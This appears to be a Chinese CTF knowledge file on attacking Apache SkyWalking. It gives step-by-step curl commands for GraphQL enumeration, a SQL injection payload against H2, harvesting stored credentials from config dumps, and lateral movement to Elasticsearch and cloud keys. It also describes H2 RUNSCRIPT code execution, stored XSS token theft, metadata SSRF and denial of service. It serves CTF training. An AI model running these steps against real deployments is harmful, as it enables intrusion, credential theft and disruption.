---
title: "CTF Web - Apache SkyWalking：GraphQL 查询面、OAL 与 UI 未授权"
categories: ["web"]
topics:
  - "SkyWalking OAP 的 GraphQL 端点与查询字段枚举"
  - "默认口令/无鉴权端口 12800 与 8080 UI 的暴露面"
  - "GraphQL 变量注入与 H2 数据库 SQL 拼接"
  - "告警、动态配置与 metrics 接口的信息泄露链"
signals:
  - "12800 端口返回 /graphql 的 introspection 结果，或 8080 出现 SkyWalking 的 UI 资源与 graphql 请求"
  - "响应 JSON 含 \"data\":{\"version\" 或 query 里出现 queryDashboards/queryAlarm/queryTrace 字段"
  - "版本字符串形如 9.x / 10.x，配置里能看到 SW_STORAGE / SW_CORE_REST_PORT"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Apache SkyWalking：GraphQL 查询面、OAL 与 UI 未授权

> **适用版本**：SkyWalking OAP/UI 6.x–10.x，GraphQL v3 端点自 9.0 引入，H2 存储覆盖 1.4 与 2.x
> **最后更新**：2026-12-10
> **覆盖**：端点与版本识别、GraphQL 字段枚举、变量注入与 H2 SQL 拼接、未授权与默认凭据、H2/ES 落盘取证、OAL 与 UI 提权链
> **参考**：GraphQL 规范、SkyWalking 官方 OAP 文档、SkyWalking GraphQL 查询协议、H2 Database 文档、OWASP GraphQL 安全备忘

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- SkyWalking 的暴露面几乎总是「UI 8080 + OAP 12800」成对出现，先确认哪一层真的可达。
- GraphQL 是唯一的数据出口，REST 只剩 `/status` 与 `/debugging/*` 两个辅助口。
- 版本决定字段名与端点路径，9.0 是 `/v3/graphql` 与 `queryTraces` 的分水岭。
- 能不能未授权读数据，取决于 `SW_AUTHENTICATION` 与 UI 反代有没有挂鉴权。
- 注入面只在 H2 存储下有 SQL 语义，`SW_STORAGE=elasticsearch` 时要换 Lucene 语法。
- 拿到任意一条 trace 不等于结束，dump 配置与 H2 落盘才是横向的入口。

按信号逐条判读：

- 看到 12800 返回 `/graphql` 的 introspection 结果，说明 OAP 直接可达且未关内省，下一步用 `{__schema{types{name}}}` 枚举 Query 字段。
- 看到 8080 出现 SkyWalking 的 UI 资源与 graphql 请求，说明 UI 反代到了 OAP，下一步直接打 `T:8080/graphql` 绕开只放通 UI 的网络策略。
- 看到响应 JSON 含 `"data":{"version"`，说明最小探针 `query{version}` 通了，下一步读版本号再选 schema。
- 看到 query 里出现 `queryDashboards/queryAlarm/queryTrace`，说明前端或对手已在用业务字段，下一步照抄这些字段做枚举。
- 看到版本字符串 9.x / 10.x，说明要用 v3 端点的字段名，下一步先试 `queryTraces` 再回退 `queryBasicTraces`。
- 看到 `SW_STORAGE` / `SW_CORE_REST_PORT`，说明拿到了部署配置，下一步判断存储是 h2 还是 elasticsearch。

| 端口 | 路径 | 用途 | 鉴权 |
| --- | --- | --- | --- |
| 12800 | `/graphql` | 8.x 主查询口 | 常无 |
| 12800 | `/v3/graphql` | 9.x 起的 v3 查询口 | 常无 |
| 12800 | `/debugging/config/dump` | 全量生效配置 | 常无 |
| 12800 | `/status` | 健康检查 | 无 |
| 8080 | `/graphql` | UI 反代到 OAP | 视部署 |
| 8080 | `/login` | UI 登录换取 token | 有 |
| 8080 | `/` | UI 静态资源 | 视部署 |

## 核心知识点

### 1. 端点与版本

- OAP 的 REST/GraphQL 端口默认 `12800`，容器里由 `SW_CORE_REST_PORT` 控制，`/graphql` 是 8.x 的主查询入口。
- 9.0 起新增 `/v3/graphql`，查询体结构由声明式字段重写，老 `/graphql` 仍在但字段语义有偏移。
- `/debugging/config/dump` 返回全部生效配置（storage、dataSource、告警规则），多数版本默认开启且不校验身份。
- `/status` 返回 `{"status":"ok"}` 与各模块启动状态，能确认 OAP 是否真的起来了。
- UI 的 `8080` 只是静态资源加反向代理，`/graphql` 会被转发到 OAP，鉴权通常只加在 OAP 侧。
- 版本号可从 UI 的 `version` 文件、`/graphql` 的 `version` 字段、`SW_VERSION` 环境变量三处读出。
- 6.x–8.x 的字段命名是 `queryBasicTraces/queryTrace`，9.x 的 v3 端点改叫 `queryTraces/queryTrace`。
- `queryDashboards`/`queryAlarm`/`queryMetricsValues` 在 8.x 已存在，入参结构在 9.x 有过调整。
- 最快判版本的方式是 `POST T:12800/graphql` 发 `{"query":"query{version}"}`，返回 `9.4.0` 之类即可确定。
- OAP 启动日志会打印 `Version:` 与 `Storage:` 两行，拿到日志等于同时拿到版本与存储类型。
- 12800 不通时先看 8080 的 `/graphql` 是否反代，很多部署只对外暴露 UI 端口。
- Kubernetes 下 Service 常只开 8080，OAP 的 12800 走 `ClusterIP`，但 UI 反代依然可达。
- 6.x 的 schema 字段更少，`queryAlarm` 需要 `alarmType` 等额外参数，缺参数会直接报错。
- `/graphql` 对 `GET` 返回 405，所有探测都必须 `POST` 且带 `Content-Type: application/json`。
- `/v3/graphql` 的变量结构与 8.x 一致，仍是顶层 `query` 加 `variables` 两个键。
- 探测时加 `Accept: application/json`，避免 UI 的 HTML 兜底页把真实错误盖掉。
- 确认版本后按对应版本的官方 schema 枚举字段，别用高版本字段去打低版本实例。
- 部分部署把 GraphQL 前缀改成 `/graphql/`，尾斜杠会 404，两个都要试。
- 反向代理可能改写路径，抓到 `X-Forwarded-Prefix` 或 404 页面里的路径就能反推真实前缀。
- 老版本 UI 的 `/graphql` 存在但返回空 `data`，说明 schema 通、数据没采，别误判为不可用。

### 2. GraphQL 面

- introspection 关闭时先发 `{"query":"{__schema{types{name}}}"}` 确认，错误信息会明确写 `introspection is not allowed`。
- 关闭后按业务语义猜：`queryBasicTraces`、`queryTrace`、`queryAlarm`、`queryMetricsValues`、`queryDashboard` 是 8.x 五件套。
- 9.x v3 的同名能力是 `queryTraces`、`queryTrace`、`queryAlarms`、`queryMetricsValues`、`queryDashboard`。
- 字段猜错时 GraphQL 回 `Cannot query field "x" on type "Query"`，这句报错本身就是字典，逐个试即可。
- `queryBasicTraces` 的入参固定为 `condition`、`duration`、`paging`、`queryOrder`，缺一个就报 `is required`。
- `duration` 是 `Duration` 输入对象，`start`/`end` 用 `yyyy-MM-dd HHmm` 格式，例如 `2026-12-01 0000`。
- `duration.step` 取 `Step` 枚举，值是 `SECOND/MINUTE/HOUR/DAY/MONTH`，只有前两个是细粒度。
- `paging` 是 `{pageNum: 1, pageSize: 100}`，`pageSize` 上限通常 100，超限是截断不是报错。
- `queryOrder` 传 `DES` 拿最新、`ASC` 拿最旧，排序字段由 `queryOrder.sort` 决定。
- `queryTrace` 只吃 `traceId`，返回的 `spans` 里有 `statement`、`endpointName`、`tags` 三个高价值字段。
- `queryAlarm` 需要 `alarmType`、`duration`、`paging`，`alarmType` 传空串可以拿全部告警。
- `queryMetricsValues` 的入参是 `condition`、`metricsName`、`duration`，`metricsName` 如 `service_resp_time`。
- `queryDashboard` 是聚合入口，`condition` 里带 `serviceId`、`endpointId`、`destServiceId`。
- 不确定端点是否活着时先打 `query{__typename}`，不触发内省限制又能拿到 200。
- GraphQL 的错误分 `errors[].message` 与 `errors[].extensions.classification`，后者能区分解析错与后端异常。
- 批量取数把 `pageSize` 固定 100、递增 `pageNum`，直到返回空数组为止。
- 所有查询共用 `POST T:12800/graphql`，header 只需 `Content-Type: application/json` 一条。
- `queryBasicTraces` 返回的 `traceIds` 与 `segmentId` 是两套 ID，回查详情要用 `traceIds` 里的值。
- 高版本把 `queryBasicTraces` 标成 deprecated 但没删，deprecated 警告不影响取数。
- 字段名大小写敏感，`querybasictraces` 会报未知字段，手抄时别改大小写。

### 3. 注入面

- GraphQL 层把 `variables` 原样交给 DAO，DAO 在 H2 侧拼 SQL，看似 ID 的字段最先被拼进去。
- `condition.serviceId` 在 H2 实现里进 `where service_id = '<value>'`，单引号闭合即可试注入。
- `condition.endpointId`、`traceId` 同理，8.x 的 `traceId` 是字符串而非 UUID 强校验。
- `queryMetricsValues` 的 `metricsName` 会拼进 `select <name> from ...`，是少见的标识符位置注入。
- `queryLogs` 的 `condition` 里 `serviceId`/`queryString` 会拼 `like '%...%'`，`queryString` 是通配注入首选。
- `ORDER BY` 由 `queryOrder.sort` 决定，`sort` 没有白名单时就是标准 ORDER BY 注入。
- `duration` 的 `start`/`end` 多数走时间格式化或参数化，`step` 在部分版本是字符串拼接。
- 布尔盲注用 `and 1=1` / `and 1=2` 看 `traces` 数组长度差，长度一样不代表没注入。
- H2 上没有 `sleep`，时间盲注改看响应耗时差，用 `curl -w '%{time_total}'` 记录基线。
- 报错注入依赖 H2 的 `ConversionException`，把字符串塞进数字位即可把值回显到 `errors[].message`。
- `information_schema.tables` 在 H2 上直接可读，`select table_name from information_schema.tables` 是常见落点。
- 存储换成 Elasticsearch 后注入面变 Lucene `query_string`，`*`、`field:value`、`field:(a OR b)` 都能枚举。
- 变量里的 payload 走 JSON 字符串，注意 `'` 与 `"` 的转义层级，JSON 内用 `\u0027` 更省事。
- GraphQL 本身不做 SQL 转义，这是它和 REST 参数化最大的差别，别默认它安全。
- 打之前先确认 `serviceId` 是否被 `Id` 标量强校验，报 `Invalid ID` 就是没有注入面。
- `like` 注入先用 `%` 看是否返回全量，再用 `_` 做单字符盲注收窄。
- 注入成功与否看三件事：数组长度、`errors` 内容、响应耗时，任一变化都值得跟进。
- 若 `queryBasicTraces` 返回 `total` 字段，用它做布尔盲注比数数组长度更稳。

### 4. 未授权与凭据

- 老版本 UI 默认 `admin/admin`，9.x 起默认账户改为首次启动生成或要求 `SW_AUTHENTICATION`。
- 但 UI 的 `/graphql` 反代经常没挂鉴权，直接打 8080 就能拿到 OAP 数据。
- `SW_AUTHENTICATION` 置空或写成 `none` 时 OAP 不校验任何请求，这是编排里最常见的配置。
- `application.yml` 的 `core.default.restPort`、`storage.h2`、`storage.elasticsearch` 决定端口与后端。
- `storage.h2` 段的 `dataSource` 有 `url`、`user`、`password`，`/debugging/config/dump` 会完整吐出。
- `SW_STORAGE=h2` 与 `SW_STORAGE=elasticsearch` 是两套完全不同的攻击面，先确认再选 payload。
- 有的部署把 `SW_CORE_REST_PORT` 改成非 12800，但 UI 反代指向的仍是内部 12800。
- UI 登录是 `POST /login`，返回 `token` 后放进 `Authorization` 头，老版本 token 是明文 base64。
- 默认口令失败时看 dump 里的 `authentication` 段，有的部署把账号直接写死在配置里。
- 多租户部署下 `tenantId` 来自 header 或 query，改一个值就可能跨租户读数据。
- `SW_AUTHENTICATION` 与 `SW_UI_AUTHENTICATION` 不一致时，UI 有登录框但 API 仍然裸奔。
- 云上常把 12800 暴露到内网 SLB，从 SSRF 或同网段机器打进去等价于未授权。
- 拿不到配置时，用 `query{version}` 的 200 与 `/login` 的 401 组合判断鉴权加在哪一层。
- 部分版本 `/graphql` 只校验 `Referer`，伪造 `Referer: T:8080` 即可过。
- 鉴权开关在 `receiver-sharing-server` 的 `authentication` 段，dump 里的字段名就是 `authentication`。
- 若 OAP 与 UI 同 Pod，UI 容器里的环境变量直接暴露 OAP 的账号口令。

### 5. 存储与落盘

- H2 默认落盘在 `~/skywalking/oap-server/data`，容器里对应 `/skywalking/data`。
- JDBC URL 形如 `jdbc:h2:file:~/skywalking/oap-server/data/sw;...`，主文件名通常是 `sw`。
- 拿到文件读权限后可用 H2 的 RunScript 或 Shell 离线打开，不需要 OAP 在跑。
- H2 1.4 与 2.x 的文件格式不兼容，工具版本必须与目标一致，否则报 `Unsupported database file version`。
- trace 表的 `statement` 列存业务 SQL，常带明文密码、密钥、内部表名。
- `endpoint_name` 列是 HTTP 路径或 RPC 方法名，能还原整张内网服务调用图。
- `segment` 与 `span` 是父子表，用 `trace_id` 串起来才是一次完整请求链。
- 告警表 `alarm_record` 有规则名与触发值，能反推业务阈值与敏感接口。
- 存储换 ES 后落盘变成 `sw_segment-*`、`sw_metrics-*` 索引，直接打 `_search` 即可。
- `data` 目录里 `sw.mv.db` 是主文件、`sw.trace.db` 是事务日志，两个都要拷走。
- 只拿 `sw.mv.db` 不拿 `sw.trace.db` 会缺最后几次写入，恢复出来少数据。
- 容器里 `/skywalking/data` 常挂 PVC，从 Pod 的 `volumeMounts` 或宿主机路径能定位。
- 老版本 H2 允许 `INIT=RUNSCRIPT FROM` 的 URL 注入，能控 `SW_STORAGE` 的 URL 就是 RCE 面。
- H2 有 `CIPHER` 选项，目标若开了数据库加密，离线打开需要同样的 key。
- 表清单用 `show tables` 或查 `information_schema.tables`，别硬猜表名。
- 拿到 db 文件后先 `select count(*)` 估规模，再决定全量导出还是按时间窗抽样。

### 6. 提权链

- `queryTrace` 的 `traceId` 没有租户过滤时，改一个 ID 就能读到别的租户的调用链。
- `/debugging/config/dump` 里的 `storage.elasticsearch.password` 与 `dataSource.password` 是横向第一跳。
- 拿到 ES 口令后打 9200 的 `_cat/indices`，能看到全部索引与文档数。
- `queryAlarm` 与 `queryMetricsValues` 的越权读取能还原业务节奏，为后续打点选时间窗。
- OAL 自定义规则在 `oal/` 目录，可写就能加规则触发全量重算，低成本做 OAP 拒绝服务。
- 动态配置部分版本允许 `POST` 改 `core.default.restPort`，改完等 OAP 重启就是一次可控破坏。
- UI 的 dashboard 支持自定义面板，`title` 与 `expression` 未转义时可打存储型 XSS。
- 管理员 token 在 localStorage，XSS 后读 `localStorage.getItem('token')` 即可整包取走。
- 从 `configuration` 表能读到 `SW_AUTHENTICATION` 实际值，判断鉴权是否真的开着。
- 拿到 ES 后 `sw_*` 索引里的 `tags` 可能带云厂商 AK/SK，是打到云控制面的关键。
- OAP 与控制面同集群时，ServiceAccount token 常挂在 `/var/run/secrets` 下。
- 告警 webhook 若可控就是 SSRF 出口，用元数据服务地址验证。
- 提权链的终点通常是对象存储或数据库，别停在读 trace 就收手。
- 横向时优先复用 dump 里的凭据，比继续挖 GraphQL 更快。
- 每一步都留证据：配置快照、trace 截图、表内容导出，写报告时按链排序。

## 攻击链与解题流程

先确定端口与版本，再枚举字段、确认未授权、找注入点，最后横向到存储。

### Step 1：确认端口与版本

**目的**：在打开任何字段猜测前先确定 OAP 端点、UI 反代与版本号，避免用错 schema。
**命令**：`curl -s -X POST T:12800/graphql -H 'Content-Type: application/json' -d '{"query":"query{version}"}'`
**失败分支**：12800 不通就看 8080 的 `/graphql` 是否反代；两者都 401/403 则转向 `/debugging/config/dump` 与 `/status` 找未鉴权口。

### Step 2：枚举可用查询字段

**目的**：拿到 Query 类型下真实存在的业务字段，确定后续能读 trace、告警还是 metrics。
**命令**：`curl -s -X POST T:12800/graphql -H 'Content-Type: application/json' -d '{"query":"{__schema{queryType{fields{name}}}}"}' | jq -r '.data.__schema.queryType.fields[].name'`
**失败分支**：introspection 被关时改发 `{"query":"query{queryBasicTraces}"}`，按报错里的 `Cannot query field` 逐个试 `queryTrace/queryAlarm/queryMetricsValues/queryDashboard`。

### Step 3：未授权读配置与告警

**目的**：用最小成本确认能读到业务数据，并顺手拿 dump 里的存储口令。
**命令**：`curl -s T:12800/debugging/config/dump | jq '{storage:.storage, auth:.authentication}'`
**失败分支**：dump 被禁就转 `queryAlarm` 拿告警记录；连告警也读不到则回 Step 2 猜 `queryLogs`。

### Step 4：定位注入点

**目的**：确认 `condition.serviceId` 等字段是否被拼进 SQL，把只读升级为可控查询。
**命令**：`curl -s -X POST T:12800/graphql -H 'Content-Type: application/json' -d '{"query":"query($c:TraceQueryCondition!){queryBasicTraces(condition:$c,duration:{start:\"2026-12-01 0000\",end:\"2026-12-13 0000\",step:MINUTE},paging:{pageNum:1,pageSize:10}){traces{segmentId}}}","variables":{"c":{"serviceId":"a\u0027 or \u00271\u0027=\u00271","traceState":"ALL","queryOrder":"DES"}}}'`
**失败分支**：报 `Invalid ID` 说明有标量校验，改打 `metricsName` 的标识符位或 `queryLogs` 的 like 条件。

### Step 5：横向到存储

**目的**：把 OAP 的读权限转成数据库或 ES 的直接访问，拿全量 trace 与凭据。
**命令**：`curl -s T:9200/_cat/indices?v | grep 'sw_'`
**失败分支**：ES 不通就看 `/skywalking/data/sw.mv.db` 是否可读，用对应版本 H2 Shell 离线打开并 `select statement from trace`。

## 常见变体与绕过

- **只开 UI 端口**：网络策略只放通 8080，UI 的 `/graphql` 反代仍转发到 OAP，判据是 `T:8080/graphql` 返回 `data` 而非 HTML。
- **v3 字段改名**：9.x 起 `queryBasicTraces` 变 `queryTraces`、`queryAlarm` 变 `queryAlarms`，判据是报 `Cannot query field`。
- **introspection 关闭**：返回 `introspection is not allowed`，判据是 `errors[].extensions.classification` 为 `ValidationError`。
- **ES 存储**：`SW_STORAGE=elasticsearch` 时注入面变 Lucene `query_string`，判据是报错出现 `parse_exception` 而非 SQL 语法错。
- **多租户隔离**：`tenantId` 来自 header `X-Tenant-Id`，判据是同一 `traceId` 换 header 后结果不同。
- **反代加 Basic Auth**：8080 返回 401 但内网 12800 裸奔，判据是 `WWW-Authenticate: Basic` 只出现在 8080。
- **H2 URL 注入**：`SW_STORAGE` 的 JDBC URL 可控时用 `INIT=RUNSCRIPT FROM`，判据是能改环境变量或启动参数。
- **dashboard 存储型 XSS**：面板 `title` 未转义，判据是保存后刷新触发 `alert` 并能读到 localStorage。

## 工具与脚本模板

    - `curl`：`curl -s -X POST T:12800/graphql -H 'Content-Type: application/json' -d @q.json`，用 `@file` 避开 shell 转义。
    - `jq`：`... | jq -r '.data.queryBasicTraces.traces[].segmentId'`，先取 ID 再回查详情。
    - introspection 模板：`{"query":"{__schema{queryType{fields{name}}}}"}`，先拿字段名再拼业务查询。
    - 版本探针：`{"query":"query{version}"}`，返回非空 `data.version` 即确认端点活着。
    - UI 指纹：`curl -s T:8080/ | grep -i 'skywalking'`，确认是原生 UI 而不是别的面板。
    - H2 文件定位：`find / -name 'sw.mv.db' 2>/dev/null`，容器里通常在 `/skywalking/data`。
    - 代理改包：Burp 里把 `/graphql` 的 `variables` 单独放行，逐个变量试注入。
    - 变量爆破：`ffuf -u T:12800/graphql -X POST -d @body.json -w fields.txt`，按响应长度筛字段名。
    - gql 客户端：`gql-cli T:12800/graphql --print-schema`，内省开着时一条命令导出 schema。
    - 时间盲注：`curl -w '%{time_total}'` 记录 payload 前后耗时，差值稳定才算命中。
    - ES 侧：`curl -s T:9200/_cat/indices?v` 与 `_search?q=sw_` 组合枚举文档。

```
query BasicTraces($c: TraceQueryCondition!, $d: Duration!, $p: Pagination!) {
  queryBasicTraces(condition: $c, duration: $d, paging: $p) {
    traces { segmentId endpointNames duration start isError traceIds }
  }
}
# variables 与 query 同级提交，结构与请求体一致
{"c":{"serviceId":"","traceState":"ALL","queryOrder":"DES"},
 "d":{"start":"2026-12-01 0000","end":"2026-12-13 0000","step":"MINUTE"},
 "p":{"pageNum":1,"pageSize":100}}
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `Cannot query field "queryBasicTraces"` | 9.x 已改名为 `queryTraces` | 先用 `query{version}` 对版本，再换字段名 |
| `introspection is not allowed` | 服务端关了内省 | 按五件套字段逐个试，把报错当字典 |
| `Invalid ID` | `serviceId` 被 `Id` 标量强校验 | 放弃该字段，改打 `metricsName` 或 `queryLogs` |
| 返回空 `traces` 数组 | 时间窗落在数据保留期外或 `step` 太粗 | 窗口拉到 7 天并把 `step` 降到 `HOUR` |
| `/graphql` 返回 HTML | 打到了 UI 静态资源而非反代路径 | 确认路径与 `Content-Type`，改 `POST` 到 `T:8080/graphql` |
| `Unsupported database file version` | H2 工具版本与目标文件不一致 | 用目标 OAP 自带的 H2 jar 或换 1.4/2.x |

- 验证：`query{version}` 必须返回非空 `data.version` 才算端点确认，只看 HTTP 200 会被 UI 兜底页骗。
- 验证：注入 payload 必须让 `traces` 长度或 `errors[].message` 发生变化，长度一样的回显不算打通。
- 验证：dump 里 `storage.*.password` 非空才算拿到凭据，空串说明要走落盘或别的路径。
- 验证：H2 文件能用对应版本打开并 `show tables` 出 `segment` 与 `trace` 才算落盘成功。

## 进阶方向

- 整理 9.x v3 与 8.x 老端点的完整字段对照表，覆盖 trace、alarm、metrics、log 四类查询。
- 分析 OAL 规则的加载流程，确认写入 `oal/` 目录是否真能触发全量重算与内存放大。
- 追踪 `INIT=RUNSCRIPT FROM` 在 `SW_STORAGE` 启动参数里的可达路径与版本限制。
- 拆解 UI dashboard 的表达式渲染，找 `title` 之外的存储型 XSS 落点。
- 对比 H2 与 ES 两种存储在 `queryLogs` 上的注入语义，整理同一 payload 的两套写法。
- 看多租户 `tenantId` 如何进入 DAO，确认跨租户读取是否真的只差一个 header。
- 评估告警 webhook 能否被改写成 SSRF 出口，以及元数据服务的可达性。
- 研究 OAP 的 `/debugging` 系列接口在 10.x 的鉴权变化，判断未授权面是否收窄。

## 参考来源

- GraphQL 规范（October 2021）
- GraphQL 内省与字段校验错误的官方说明
- Apache SkyWalking 官方文档：OAP Server 与 GraphQL Query Protocol
- Apache SkyWalking 官方文档：Storage 与 Configuration
- H2 Database 官方文档：JDBC URL、RunScript 与 Shell
- OWASP GraphQL 安全备忘
